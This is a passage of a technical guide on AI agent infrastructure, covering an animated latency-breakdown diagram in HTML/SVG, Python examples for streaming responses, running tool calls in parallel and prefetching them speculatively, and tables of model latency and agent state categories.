    :root[data-theme="dark"] .dd-zone { fill: rgba(245,245,245,0.03); stroke: rgba(245,245,245,0.14); }
    :root[data-theme="dark"] .dd-box-focal { fill: rgba(240,138,89,0.12); stroke: #f08a59; }
    :root[data-theme="dark"] .dd-box-backend { fill: #393e53; stroke: #f5f5f5; }
    :root[data-theme="dark"] .dd-box-store { fill: rgba(245,245,245,0.06); stroke: #bfc0c0; }
    :root[data-theme="dark"] .dd-box-external { fill: rgba(245,245,245,0.04); stroke: rgba(245,245,245,0.32); }
    :root[data-theme="dark"] .dd-box-input { fill: rgba(191,192,192,0.10); stroke: #949eb2; }
    :root[data-theme="dark"] .dd-box-optional { fill: rgba(245,245,245,0.03); stroke: rgba(245,245,245,0.26); }
    :root[data-theme="dark"] .dd-box-security { fill: rgba(240,138,89,0.07); stroke: rgba(240,138,89,0.60); }
    :root[data-theme="dark"] .dd-tag-focal { stroke: rgba(240,138,89,0.55); }
    :root[data-theme="dark"] .dd-tag-ink { stroke: rgba(245,245,245,0.38); }
    :root[data-theme="dark"] .dd-tag-muted { stroke: rgba(191,192,192,0.45); }
    :root[data-theme="dark"] .dd-tag-soft { stroke: rgba(148,158,178,0.45); }
    :root[data-theme="dark"] .dd-txt-ink { fill: #f5f5f5; }
    :root[data-theme="dark"] .dd-txt-muted { fill: #bfc0c0; }
    :root[data-theme="dark"] .dd-txt-soft { fill: #949eb2; }
    :root[data-theme="dark"] .dd-txt-accent { fill: #f08a59; }
    :root[data-theme="dark"] .dd-txt-link { fill: #739fdf; }
    :root[data-theme="dark"] .dd-wm-ink { fill: rgba(245,245,245,0.06); }
    :root[data-theme="dark"] .dd-wm-accent { fill: rgba(240,138,89,0.10); }
    :root[data-theme="dark"] .dd-line-muted { stroke: #bfc0c0; }
    :root[data-theme="dark"] .dd-line-soft { stroke: rgba(245,245,245,0.22); }
    :root[data-theme="dark"] .dd-line-accent { stroke: #f08a59; }
    :root[data-theme="dark"] .dd-line-link { stroke: #739fdf; }
    :root[data-theme="dark"] .dd-rule { stroke: rgba(245,245,245,0.12); }
    :root[data-theme="dark"] .dd-marker-muted { fill: #bfc0c0; }
    :root[data-theme="dark"] .dd-marker-accent { fill: #f08a59; }
    :root[data-theme="dark"] .dd-marker-link { fill: #739fdf; }
    :root[data-theme="dark"] .dd-marker-open { stroke: #bfc0c0; }
    :root[data-theme="dark"] .dd-hollow-tri { fill: #2d3142; stroke: #f5f5f5; }
    :root[data-theme="dark"] .dd-filled-dia { fill: #f5f5f5; stroke: #f5f5f5; }

    body {
      margin: 0;
      padding: 20px 24px 18px;
      color: var(--color-ink);
      background: var(--color-paper);
      font-family: var(--font-sans);
    }
    [data-motion-root] {
      width: 100%;
      max-width: 1668px;
      min-width: 0;
      margin: 0 auto;
    }
    .eyebrow {
      margin: 0 0 6px;
      color: var(--color-muted);
      font: 500 11px/1.4 var(--font-mono); letter-spacing: 0.18em; text-transform: uppercase;
    }
    h1 {
      margin: 0 0 16px;
      font-family: var(--font-serif);
      font-size: clamp(1.35rem, 2vw + 0.6rem, 1.75rem);
      font-weight: 400;
      letter-spacing: -0.02em;
      line-height: 1.18;
      color: var(--color-ink);
    }
    .diagram-container { width: 100%; overflow-x: auto; }
    svg { display: block; width: 100%; min-width: 1668px; }

    .motion-ready [data-motion-item] {
      opacity: .14;
      transform: translateY(6px);
      transform-box: fill-box;
      transform-origin: center;
      transition: opacity var(--motion-step) var(--motion-ease),
                  transform var(--motion-step) var(--motion-ease);
    }
    .motion-ready [data-motion-item].is-visible,
    .motion-ready[data-frame="end"] [data-motion-item],
    .motion-ready[data-frame="static"] [data-motion-item] {
      opacity: 1;
      transform: none;
    }
    .draw-path {
      fill: none;
      stroke: var(--color-accent);
      stroke-width: 2.4;
      stroke-dasharray: 1;
      stroke-dashoffset: 1;
      pointer-events: none;
    }
    .motion-ready .draw-path.is-visible {
      animation: draw-path var(--motion-step) linear forwards;
    }
    @keyframes draw-path { to { stroke-dashoffset: 0; } }

    [data-motion-controls] {
      display: none;
      align-items: center;
      flex-wrap: wrap;
      gap: 6px;
      margin-top: 12px;
      padding-top: 10px;
      border-top: 1px solid var(--color-rule);
    }
    .motion-ready [data-motion-controls] { display: flex; }
    [data-motion-controls][hidden] { display: none !important; }
    [data-motion-controls] button {
      min-width: 44px;
      min-height: 44px;
      padding: 6px 11px;
      border: 1px solid var(--color-rule-solid);
      border-radius: 4px;
      color: var(--color-ink);
      background: var(--color-card);
      font: 600 11.5px/1 var(--font-sans);
      cursor: pointer;
    }
    [data-motion-controls] button:hover { border-color: var(--color-accent); }
    [data-motion-controls] button:focus-visible {
      outline: 2px solid var(--color-accent);
      outline-offset: 2px;
    }
    [data-motion-controls] button:disabled { cursor: not-allowed; opacity: .42; }
    .keyboard-help {
      color: var(--color-soft);
      font: 400 10.5px/1.4 var(--font-mono);
      margin-left: 4px;
    }
    [data-motion-status-visible] {
      margin-left: auto;
      color: var(--color-muted);
      font: 500 11px/1.4 var(--font-mono);
    }
    .sr-only {
      position: absolute;
      width: 1px;
      height: 1px;
      padding: 0;
      margin: -1px;
      overflow: hidden;
      clip: rect(0,0,0,0);
      white-space: nowrap;
      border: 0;
    }
    noscript p {
      margin: 10px 0 0;
      color: var(--color-muted);
      font: 500 11px/1.4 var(--font-mono);
    }
    html[data-motion="static"] [data-motion-controls],
    html[data-motion="static"] [data-motion-decorative] { display: none !important; }
    html[data-motion="static"] [data-motion-item] {
      opacity: 1 !important;
      transform: none !important;
      animation: none !important;
      transition: none !important;
    }
    html[data-motion="step"] [data-motion-controls],
    html[data-motion="step"] [data-motion-decorative] { display: none !important; }
    html[data-motion="step"] [data-motion-item] {
      animation: none !important;
      transition: none !important;
    }
    @media (prefers-reduced-motion: reduce) {
      *, *::before, *::after {
        animation-duration: .001ms !important;
        animation-iteration-count: 1 !important;
        scroll-behavior: auto !important;
        transition-duration: .001ms !important;
      }
      [data-motion-item] { opacity: 1 !important; transform: none !important; }
      [data-motion-decorative] { display: none !important; }
      [data-motion-controls] { display: none !important; }
    }
    @media print {
      :root {
        color-scheme: light;
        --color-paper: #f5f5f5;
        --color-ink: #2d3142;
        --color-muted: #4f5d75;
      }
      .diagram-container { overflow-x: visible; }
      svg { min-width: 0; }
      [data-motion-controls], [data-motion-decorative] { display: none !important; }
      [data-motion-item] {
        opacity: 1 !important;
        transform: none !important;
        animation: none !important;
        transition: none !important;
      }
    }
  </style>
</head>
<body>
  <main data-motion-root data-motion-mode="reveal" data-step-count="5" data-step-current="5" data-frame="static" data-static-frame="complete">
    <p class="eyebrow">Architecture · Ai Agents</p>
    <h1>Where Time Goes in an Agent Request</h1>
    <div class="diagram-container">
      <svg viewBox="0 0 1668 416" xmlns="http://www.w3.org/2000/svg" role="img" aria-labelledby="10-agent-infrastructure-7-7-title 10-agent-infrastructure-7-7-desc">
        <title id="10-agent-infrastructure-7-7-title">Where Time Goes in an Agent Request</title>
        <desc id="10-agent-infrastructure-7-7-desc">Architecture diagram for Where Time Goes in an Agent Request illustrating relationships across TTFB (50ms) Network, auth, routing (Low leverage), LLM Call #1 (1-5s) Model inference (HIGH leverage), Tool Execution (0.1-5s</desc>
        <defs>
          <pattern id="10-agent-infrastructure-7-7-dots" width="22" height="22" patternUnits="userSpaceOnUse">
            <circle class="dd-dot" cx="1" cy="1" r="0.9" fill="rgba(45,49,66,0.10)"/>
          </pattern>
          <marker id="10-agent-infrastructure-7-7-arrow" markerWidth="8" markerHeight="6" refX="7" refY="3" orient="auto">
            <polygon class="dd-marker-muted" points="0 0, 8 3, 0 6" fill="#4f5d75"/>
          </marker>
          <marker id="10-agent-infrastructure-7-7-arrow-accent" markerWidth="8" markerHeight="6" refX="7" refY="3" orient="auto">
            <polygon class="dd-marker-accent" points="0 0, 8 3, 0 6" fill="#bf4520"/>
          </marker>
          <marker id="10-agent-infrastructure-7-7-arrow-link" markerWidth="8" markerHeight="6" refX="7" refY="3" orient="auto">
            <polygon class="dd-marker-link" points="0 0, 8 3, 0 6" fill="#2e5aa8"/>
          </marker>
          <marker id="10-agent-infrastructure-7-7-arrow-open" markerWidth="8" markerHeight="6" refX="7" refY="3" orient="auto">
            <polyline class="dd-marker-open" points="0 0, 8 3, 0 6" fill="none" stroke="#4f5d75" stroke-width="1.2"/>
          </marker>
        </defs>
        <rect class="dd-bg" width="100%" height="100%" fill="#f5f5f5"/>
        <rect width="100%" height="100%" fill="url(#10-agent-infrastructure-7-7-dots)" opacity="0.55"/>
        <rect class="dd-zone" x="56" y="108" width="1572" height="128" rx="8" fill="rgba(45,49,66,0.02)" stroke="rgba(45,49,66,0.12)" stroke-width="0.8" stroke-dasharray="5,4"/>
        <rect class="dd-mask" x="68" y="112" width="132" height="12" rx="2" fill="#f5f5f5"/>
        <text class="dd-txt-soft" x="134" y="121" fill="#5a6580" font-size="7" font-weight="500" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.14em">AGENT LATENCY BREAKDO…</text>
        <path class="dd-line-accent" d="M 272,178 H 308 V 182 H 404" fill="none" stroke="#bf4520" stroke-width="1.4" marker-end="url(#10-agent-infrastructure-7-7-arrow-accent)"/>
        <path class="dd-line-muted" d="M 628,174 H 658 Q 664,174 664,180 V 180 Q 664,186 670,186 H 760" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#10-agent-infrastructure-7-7-arrow)"/>
        <path class="dd-line-muted" d="M 964,170 H 992 Q 1000,170 1000,178 V 182 Q 1000,190 1008,190 H 1096" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#10-agent-infrastructure-7-7-arrow)"/>
        <path class="dd-line-muted" d="M 1284,166 H 1314 Q 1320,166 1320,172 V 172 Q 1320,178 1326,178 H 1416" fill="none" stroke="#4f5d75" stroke-width="1.2" marker-end="url(#10-agent-infrastructure-7-7-arrow)"/>
        <path data-motion-item data-step="2" data-motion-decorative aria-hidden="true" focusable="false" pathLength="1" class="draw-path" d="M 272,178 H 308 V 182 H 404"/>
        <g data-motion-item data-step="1" aria-label="Stage 1: TTFB (50ms)">
          <rect class="dd-mask" x="72" y="136" width="200" height="84" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-security" x="72" y="136" width="200" height="84" rx="6" fill="rgba(191,69,32,0.05)" stroke="rgba(191,69,32,0.50)" stroke-width="1" stroke-dasharray="4,4"/>
          <rect class="dd-tag-focal" x="80" y="142" width="32" height="12" rx="2" fill="transparent" stroke="rgba(191,69,32,0.50)" stroke-width="0.8"/>
          <text class="dd-txt-accent" x="96" y="151" fill="#bf4520" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">AUTH</text>
          <text class="dd-txt-ink" x="172" y="175" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">TTFB (50ms)</text>
          <text class="dd-txt-muted" x="172" y="193" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">Network, auth, routing · (Low</text>
          <text class="dd-txt-muted" x="172" y="206" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">leverage)</text>
        </g>
        <g data-motion-item data-step="2" aria-label="Stage 2: LLM Call #1 (1-5s)">
          <rect class="dd-mask" x="404" y="144" width="224" height="68" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-focal" x="404" y="144" width="224" height="68" rx="6" fill="rgba(191,69,32,0.08)" stroke="#bf4520" stroke-width="1"/>
          <rect class="dd-tag-focal" x="412" y="150" width="28" height="12" rx="2" fill="transparent" stroke="rgba(191,69,32,0.50)" stroke-width="0.8"/>
          <text class="dd-txt-accent" x="426" y="159" fill="#bf4520" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">AI</text>
          <text class="dd-txt-ink" x="516" y="181" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">LLM Call #1 (1-5s)</text>
          <text class="dd-txt-muted" x="516" y="199" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">Model inference · (HIGH leverage)</text>
          <text class="dd-wm-accent" x="620" y="206" fill="rgba(191,69,32,0.08)" font-size="28" font-weight="600" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="end">01</text>
        </g>
        <g data-motion-item data-step="3" aria-label="Stage 3: Tool Execution (0.1-5s)">
          <rect class="dd-mask" x="760" y="136" width="204" height="84" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-store" x="760" y="136" width="204" height="84" rx="6" fill="rgba(45,49,66,0.05)" stroke="#4f5d75" stroke-width="1"/>
          <rect class="dd-tag-muted" x="768" y="142" width="28" height="12" rx="2" fill="transparent" stroke="rgba(79,93,117,0.45)" stroke-width="0.8"/>
          <text class="dd-txt-muted" x="782" y="151" fill="#4f5d75" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">DB</text>
          <text class="dd-txt-ink" x="862" y="175" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Tool Execution (0.1-5s)</text>
          <text class="dd-txt-muted" x="862" y="193" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">External APIs, DB, sandbox ·</text>
          <text class="dd-txt-muted" x="862" y="206" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">(MEDIUM leverage)</text>
        </g>
        <g data-motion-item data-step="4" aria-label="Stage 4: LLM Call #2 (1-5s)">
          <rect class="dd-mask" x="1096" y="136" width="188" height="84" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-backend" x="1096" y="136" width="188" height="84" rx="6" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
          <rect class="dd-tag-ink" x="1104" y="142" width="28" height="12" rx="2" fill="transparent" stroke="rgba(45,49,66,0.38)" stroke-width="0.8"/>
          <text class="dd-txt-ink" x="1118" y="151" fill="#2d3142" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">AI</text>
          <text class="dd-txt-ink" x="1190" y="175" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">LLM Call #2 (1-5s)</text>
          <text class="dd-txt-muted" x="1190" y="193" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">Synthesis inference · (HIGH</text>
          <text class="dd-txt-muted" x="1190" y="206" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">leverage)</text>
        </g>
        <g data-motion-item data-step="5" aria-label="Stage 5: Post-Processing (50ms)">
          <rect class="dd-mask" x="1416" y="144" width="196" height="68" rx="6" fill="#f5f5f5"/>
          <rect class="dd-box-store" x="1416" y="144" width="196" height="68" rx="6" fill="rgba(45,49,66,0.05)" stroke="#4f5d75" stroke-width="1"/>
          <rect class="dd-tag-muted" x="1424" y="150" width="36" height="12" rx="2" fill="transparent" stroke="rgba(79,93,117,0.45)" stroke-width="0.8"/>
          <text class="dd-txt-muted" x="1442" y="159" fill="#4f5d75" font-size="7" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle" letter-spacing="0.08em">STORE</text>
          <text class="dd-txt-ink" x="1514" y="181" fill="#2d3142" font-size="12" font-weight="600" font-family="'Geist', system-ui, sans-serif" text-anchor="middle">Post-Processing (50ms)</text>
          <text class="dd-txt-muted" x="1514" y="199" fill="#4f5d75" font-size="9" font-family="'Geist Mono', ui-monospace, monospace" text-anchor="middle">Formatting, logging</text>
        </g>
        <line class="dd-rule" x1="40" y1="364" x2="1628" y2="364" stroke="rgba(45,49,66,0.10)" stroke-width="0.8"/>
        <text class="dd-txt-muted" x="40" y="380" fill="#4f5d75" font-size="8" font-family="'Geist Mono', ui-monospace, monospace" letter-spacing="0.16em">LEGEND</text>
        <rect class="dd-box-security" x="40" y="392" width="14" height="10" rx="2" fill="rgba(191,69,32,0.05)" stroke="rgba(191,69,32,0.50)" stroke-width="1" stroke-dasharray="4,4"/>
        <text class="dd-txt-muted" x="60" y="400" fill="#4f5d75" font-size="8.5" font-family="'Geist', system-ui, sans-serif">Security / policy</text>
        <rect class="dd-box-focal" x="170" y="392" width="14" height="10" rx="2" fill="rgba(191,69,32,0.08)" stroke="#bf4520" stroke-width="1"/>
        <text class="dd-txt-muted" x="190" y="400" fill="#4f5d75" font-size="8.5" font-family="'Geist', system-ui, sans-serif">Focal / primary</text>
        <rect class="dd-box-store" x="290" y="392" width="14" height="10" rx="2" fill="rgba(45,49,66,0.05)" stroke="#4f5d75" stroke-width="1"/>
        <text class="dd-txt-muted" x="310" y="400" fill="#4f5d75" font-size="8.5" font-family="'Geist', system-ui, sans-serif">Store / state</text>
        <rect class="dd-box-backend" x="400" y="392" width="14" height="10" rx="2" fill="#ffffff" stroke="#2d3142" stroke-width="1"/>
        <text class="dd-txt-muted" x="420" y="400" fill="#4f5d75" font-size="8.5" font-family="'Geist', system-ui, sans-serif">Service / step</text>
      </svg>
    </div>
    <div data-motion-controls role="group" aria-label="Diagram playback controls">
      <button type="button" data-motion-action="prev">Previous</button>
      <button type="button" data-motion-action="play" aria-pressed="false">Play</button>
      <button type="button" data-motion-action="pause" aria-pressed="true">Pause</button>
      <button type="button" data-motion-action="next">Next</button>
      <button type="button" data-motion-action="replay">Replay</button>
      <span class="keyboard-help">←/→ step · Space play/pause · R replay</span>
      <span data-motion-status-visible aria-hidden="true">Step <span data-motion-step-label>5</span> of 5</span>
    </div>
    <p class="sr-only" data-motion-status role="status" aria-live="polite" aria-atomic="true"></p>
    <noscript><p>Animation controls require JavaScript. The complete final diagram is shown above.</p></noscript>
  </main>
  <script data-diagram-controls>
    (() => {
      const params = new URLSearchParams(location.search);
      const staticOverride = params.get('motion') === 'static' || document.documentElement.dataset.motion === 'static';
      const requestedStep = params.get('step');
      const reduce = matchMedia('(prefers-reduced-motion: reduce)');
      document.fonts.ready.then(() => { document.documentElement.dataset.fontsReady = 'true'; });

      document.querySelectorAll('[data-motion-root]').forEach((root) => {
        const count = Number(root.dataset.stepCount);
        const hold = parseFloat(getComputedStyle(root).getPropertyValue('--motion-hold')) || 720;
        const parsedStep = requestedStep !== null && /^\d+$/.test(requestedStep) ? Number(requestedStep) : null;
        const exactStep = params.get('motion') === 'step' && Number.isSafeInteger(parsedStep) && parsedStep >= 0 && parsedStep <= count ? parsedStep : null;
        const items = [...root.querySelectorAll('[data-motion-item]')];
        const labels = Array.from({ length: count + 1 }, (_, index) => index === 0
          ? 'Ready'
          : items.filter((item) => !item.hasAttribute('data-motion-decorative') && Number(item.dataset.step) === index)
              .map((item) => item.getAttribute('aria-label')).join('; '));
        const controls = root.querySelector('[data-motion-controls]');
        const status = root.querySelector('[data-motion-status]');
        const visibleStep = root.querySelector('[data-motion-step-label]');
        let step = count;
        let timer = 0;
        let playing = false;
        let stepBeforeReduce = 0;
        let resumeAfterReduce = root.dataset.motionMode === 'reveal';

        const buttons = (action) => controls.querySelector(`[data-motion-action="${action}"]`);
        const clearClock = () => { window.clearTimeout(timer); timer = 0; };
        const announce = () => { status.textContent = `Step ${step} of ${count}: ${labels[step] || 'Complete'}`; };
        const setControlsAvailable = (available) => {
          controls.hidden = !available;
          controls.setAttribute('aria-hidden', String(!available));
          controls.dataset.playbackDisabled = String(!available);
          controls.querySelectorAll('button').forEach((control) => { control.disabled = !available; });
        };

        function render(next, userInitiated = false) {
          step = Math.max(0, Math.min(count, next));
          root.dataset.stepCurrent = String(step);
          root.dataset.frame = step === count ? 'end' : step === 0 ? 'start' : 'step';
          items.forEach((item) => {
            const itemStep = Number(item.dataset.step);
            item.classList.toggle('is-visible', itemStep <= step);
            item.classList.toggle('is-current', itemStep === step);
          });
          if (visibleStep) visibleStep.textContent = String(step);
          const unavailable = controls.dataset.playbackDisabled === 'true';
          buttons('prev').disabled = unavailable || step === 0;
          buttons('next').disabled = unavailable || step === count;
          if (userInitiated) announce();
        }

        function pause(userInitiated = false) {
          clearClock();
          playing = false;
          root.classList.remove('is-playing');
          buttons('play').setAttribute('aria-pressed', 'false');
          buttons('pause').setAttribute('aria-pressed', 'true');
          if (userInitiated) status.textContent = `Paused at step ${step} of ${count}`;
        }

        function finish() {
          pause(false);
          root.dataset.frame = 'end';
          status.textContent = `Complete · step ${count} of ${count}`;
        }

        function tick() {
          if (!playing) return;
          if (step >= count) { finish(); return; }
          render(step + 1, false);
          if (step >= count) { finish(); return; }
          timer = window.setTimeout(tick, hold);
        }

        function play(fromStart = false, userInitiated = false) {
          clearClock();
          if (fromStart || step >= count) render(0, userInitiated);
          playing = true;
          root.classList.add('is-playing');
          buttons('play').setAttribute('aria-pressed', 'true');
          buttons('pause').setAttribute('aria-pressed', 'false');
          timer = window.setTimeout(tick, hold);
        }

        controls.addEventListener('click', (event) => {
          const button = event.target.closest('[data-motion-action]');
          if (!button) return;
          const action = button.dataset.motionAction;
          if (action === 'play') play(false, true);
          if (action === 'pause') pause(true);
          if (action === 'replay') play(true, true);
          if (action === 'prev') { pause(false); render(step - 1, true); }
          if (action === 'next') { pause(false); render(step + 1, true); }
        });

        root.addEventListener('keydown', (event) => {
          if (event.target.matches('input, textarea, select, a[href]')) return;
          const keys = { ArrowLeft: step - 1, ArrowRight: step + 1, Home: 0, End: count };
          if (event.code === 'Space' && !event.target.closest('button')) {
            event.preventDefault();
            playing ? pause(true) : play(false, true);
            return;
          }
          if (!event.ctrlKey && !event.metaKey && !event.altKey && event.key.toLowerCase() === 'r') {
            event.preventDefault();
            play(true, true);
            return;
          }
          if (!(event.key in keys)) return;
          event.preventDefault();
          pause(false);
          render(keys[event.key], true);
        });

        document.addEventListener('visibilitychange', () => {
          if (document.visibilityState === 'hidden' && playing) pause(false);
        });
        reduce.addEventListener('change', (event) => {
          if (event.matches && root.dataset.motionState !== 'reduced') {
            stepBeforeReduce = step;
            resumeAfterReduce = playing;
          }
          pause(false);
          if (event.matches) {
            setControlsAvailable(false);
            render(count, false);
            root.dataset.frame = 'static';
            root.dataset.motionState = 'reduced';
            status.textContent = 'Reduced motion · complete static frame · playback controls unavailable';
          } else if (staticOverride || root.dataset.motionMode === 'none') {
            setControlsAvailable(false);
            render(count, false);
            root.dataset.frame = 'static';
            root.dataset.motionState = 'static';
            status.textContent = 'Static frame · complete diagram · playback controls unavailable';
          } else {
            delete root.dataset.motionState;
            if (exactStep !== null) {
              setControlsAvailable(false);
              render(exactStep, false);
              root.dataset.frame = 'step';
              root.dataset.motionState = 'test';
              status.textContent = `Test frame · step ${step} of ${count} · playback controls unavailable`;
            } else {
              setControlsAvailable(true);
              render(stepBeforeReduce, false);
              status.textContent = `Ready · step ${step} of ${count}`;
              if (resumeAfterReduce && root.dataset.motionMode === 'reveal') {
                play(false, false);
              }
            }
            resumeAfterReduce = false;
          }
        });

        if (staticOverride) {
          document.documentElement.dataset.motion = 'static';
          pause(false);
          setControlsAvailable(false);
          render(count, false);
          root.dataset.frame = 'static';
          root.dataset.motionState = 'static';
          status.textContent = 'Static frame · complete diagram · playback controls unavailable';
        } else if (reduce.matches || root.dataset.motionMode === 'none') {
          pause(false);
          setControlsAvailable(false);
          render(count, false);
          root.dataset.frame = 'static';
          root.dataset.motionState = reduce.matches ? 'reduced' : 'static';
          status.textContent = reduce.matches
            ? 'Reduced motion · complete static frame · playback controls unavailable'
            : 'Static frame · complete diagram · playback controls unavailable';
        } else if (exactStep !== null) {
          document.documentElement.dataset.motion = 'step';
          pause(false);
          setControlsAvailable(false);
          render(exactStep, false);
          root.dataset.frame = 'step';
          root.dataset.motionState = 'test';
          status.textContent = `Test frame · step ${step} of ${count} · playback controls unavailable`;
        } else if (root.dataset.motionMode === 'reveal') {
          setControlsAvailable(true);
          render(0, false);
          play(false, false);
        } else {
          pause(false);
          setControlsAvailable(true);
          render(0, false);
          status.textContent = `Ready · step 0 of ${count}`;
        }
        root.classList.add('motion-ready');
      });
    })();
  </script>
</body>
</html>
```

### Streaming

Streaming is the most impactful latency optimization for user-facing agents. Instead of waiting 5-10 seconds for a complete response, users see tokens appear within 200ms.

```python
# Server-Sent Events (SSE) streaming for agent responses
from fastapi import FastAPI, Request
from fastapi.responses import StreamingResponse
from anthropic import Anthropic
import json

app = FastAPI()
client = Anthropic()


@app.post("/agent/stream")
async def stream_agent(request: Request):
    body = await request.json()

    async def event_generator():
        messages = [{"role": "user", "content": body["message"]}]
        tools = load_tools()

        while True:
            # Stream the LLM response token by token
            with client.messages.stream(
                model="claude-sonnet-4-20250514",
                max_tokens=4096,
                tools=tools,
                messages=messages,
            ) as stream:
                collected_content = []

                for event in stream:
                    if event.type == "content_block_delta":
                        if hasattr(event.delta, "text"):
                            yield f"data: {json.dumps({'type': 'text', 'content': event.delta.text})}\n\n"

                    elif event.type == "content_block_start":
                        if event.content_block.type == "tool_use":
                            yield f"data: {json.dumps({'type': 'tool_start', 'tool': event.content_block.name})}\n\n"

                response = stream.get_final_message()
                collected_content = response.content

            messages.append({"role": "assistant", "content": collected_content})

            if response.stop_reason == "end_turn":
                yield f"data: {json.dumps({'type': 'done'})}\n\n"
                break

            if response.stop_reason == "tool_use":
                tool_results = await execute_tools_parallel(collected_content)
                messages.append({"role": "user", "content": tool_results})

                yield f"data: {json.dumps({'type': 'tool_complete'})}\n\n"

    return StreamingResponse(
        event_generator(),
        media_type="text/event-stream",
        headers={
            "Cache-Control": "no-cache",
            "Connection": "keep-alive",
        },
    )
```

### Parallel Tool Execution

When the LLM requests multiple tool calls in a single turn, execute them in parallel rather than sequentially.

```python
import asyncio
from typing import Any


async def execute_tools_parallel(
    content_blocks: list[dict],
) -> list[dict]:
    """Execute all tool calls from a single LLM turn in parallel."""
    tool_use_blocks = [
        block for block in content_blocks
        if block.get("type") == "tool_use" or getattr(block, "type", None) == "tool_use"
    ]

    if not tool_use_blocks:
        return []

    # Execute all tool calls concurrently
    tasks = [
        execute_single_tool(block)
        for block in tool_use_blocks
    ]
    results = await asyncio.gather(*tasks, return_exceptions=True)

    tool_results = []
    for block, result in zip(tool_use_blocks, results):
        tool_id = block.get("id", getattr(block, "id", ""))
        if isinstance(result, Exception):
            tool_results.append({
                "type": "tool_result",
                "tool_use_id": tool_id,
                "content": f"Error: {result}",
                "is_error": True,
            })
        else:
            tool_results.append({
                "type": "tool_result",
                "tool_use_id": tool_id,
                "content": str(result),
            })

    return tool_results


async def execute_single_tool(block: Any) -> str:
    """Execute a single tool call with timeout."""
    name = block.get("name", getattr(block, "name", ""))
    input_data = block.get("input", getattr(block, "input", {}))

    tool_fn = TOOL_REGISTRY.get(name)
    if tool_fn is None:
        raise ValueError(f"Unknown tool: {name}")

    # Enforce per-tool timeout
    timeout = TOOL_TIMEOUTS.get(name, 30)
    return await asyncio.wait_for(tool_fn(input_data), timeout=timeout)


TOOL_TIMEOUTS = {
    "search": 10,
    "read_file": 5,
    "run_code": 30,
    "web_fetch": 15,
}
```

### Speculative Execution

Start likely next steps before the current step completes. This is a latency optimization borrowed from CPU architecture.

```python
class SpeculativeAgent:
    """
    Speculatively pre-fetches likely tool results while the LLM is still
    generating, reducing wait time for common patterns.
    """

    def __init__(self):
        self.prediction_cache: dict[str, Any] = {}

    async def run_with_speculation(self, messages: list[dict]) -> str:
        # Start LLM call
        llm_task = asyncio.create_task(self._call_llm(messages))

        # While LLM is thinking, predict likely tool calls and pre-fetch
        predictions = self._predict_tool_calls(messages)
        prefetch_tasks = {
            key: asyncio.create_task(self._prefetch(prediction))
            for key, prediction in predictions.items()
        }

        response = await llm_task

        # Check if any predictions match actual tool calls
        for tool_block in self._extract_tool_calls(response):
            cache_key = self._make_cache_key(tool_block)
            if cache_key in prefetch_tasks:
                # Cache hit -- use pre-fetched result
                result = await prefetch_tasks[cache_key]
                self.prediction_cache[cache_key] = result

        # Cancel unused prefetches
        for key, task in prefetch_tasks.items():
            if key not in self.prediction_cache:
                task.cancel()

        return response

    def _predict_tool_calls(
        self, messages: list[dict]
    ) -> dict[str, dict]:
        """
        Predict likely tool calls based on conversation patterns.

        Examples:
        - "What's in file X?" --> predict read_file(X)
        - "Search for Y" --> predict search(Y)
        - After reading a file, predict reading related files
        """
        predictions = {}
        last_message = messages[-1].get("content", "")

        # Pattern: file reference --> likely read_file
        file_patterns = self._extract_file_paths(last_message)
        for path in file_patterns:
            key = f"read_file:{path}"
            predictions[key] = {"tool": "read_file", "input": {"path": path}}

        return predictions
```

### Model Selection for Latency

```
MODEL LATENCY COMPARISON (approximate):

Model          TTFT*    Tokens/sec   Typical Response
------         -----    ----------   ----------------
Haiku          200ms    150 tok/s    0.5-1s
Sonnet         300ms    80 tok/s     1-3s
Opus           800ms    40 tok/s     3-10s

*TTFT = Time to First Token

STRATEGY:
  - Use Haiku for routing/classification (200ms overhead)
  - Use Sonnet for main agent loop (best speed/quality)
  - Use Opus only when quality demands it
  - Stream always to reduce perceived latency
```

---

## 5. State Management at Scale

### State Categories in Agent Systems

```
STATE TYPE          LIFETIME        STORAGE         EXAMPLE
----------          --------        -------         -------
Conversation        Minutes-Hours   Redis/Memory    Chat messages, tool results
Session             Hours-Days      Redis + DB      User preferences, auth
Agent Execution     Seconds-Mins    Memory/Redis    Current step, loop counter
Checkpoint          Days-Weeks      Database/S3     Resumable agent state
Long-term Memory    Months-Years    Vector DB + DB  User facts, preferences
Artifacts           Permanent       S3/GCS          Generated files, code
```

### Distributed Checkpointing

Checkpointing allows agents to resume after failures, scale across machines, and support long-running workflows.

```python
import json
import hashlib
from dataclasses import dataclass, asdict
from datetime import datetime, timezone


@dataclass(frozen=True)
class AgentCheckpoint:
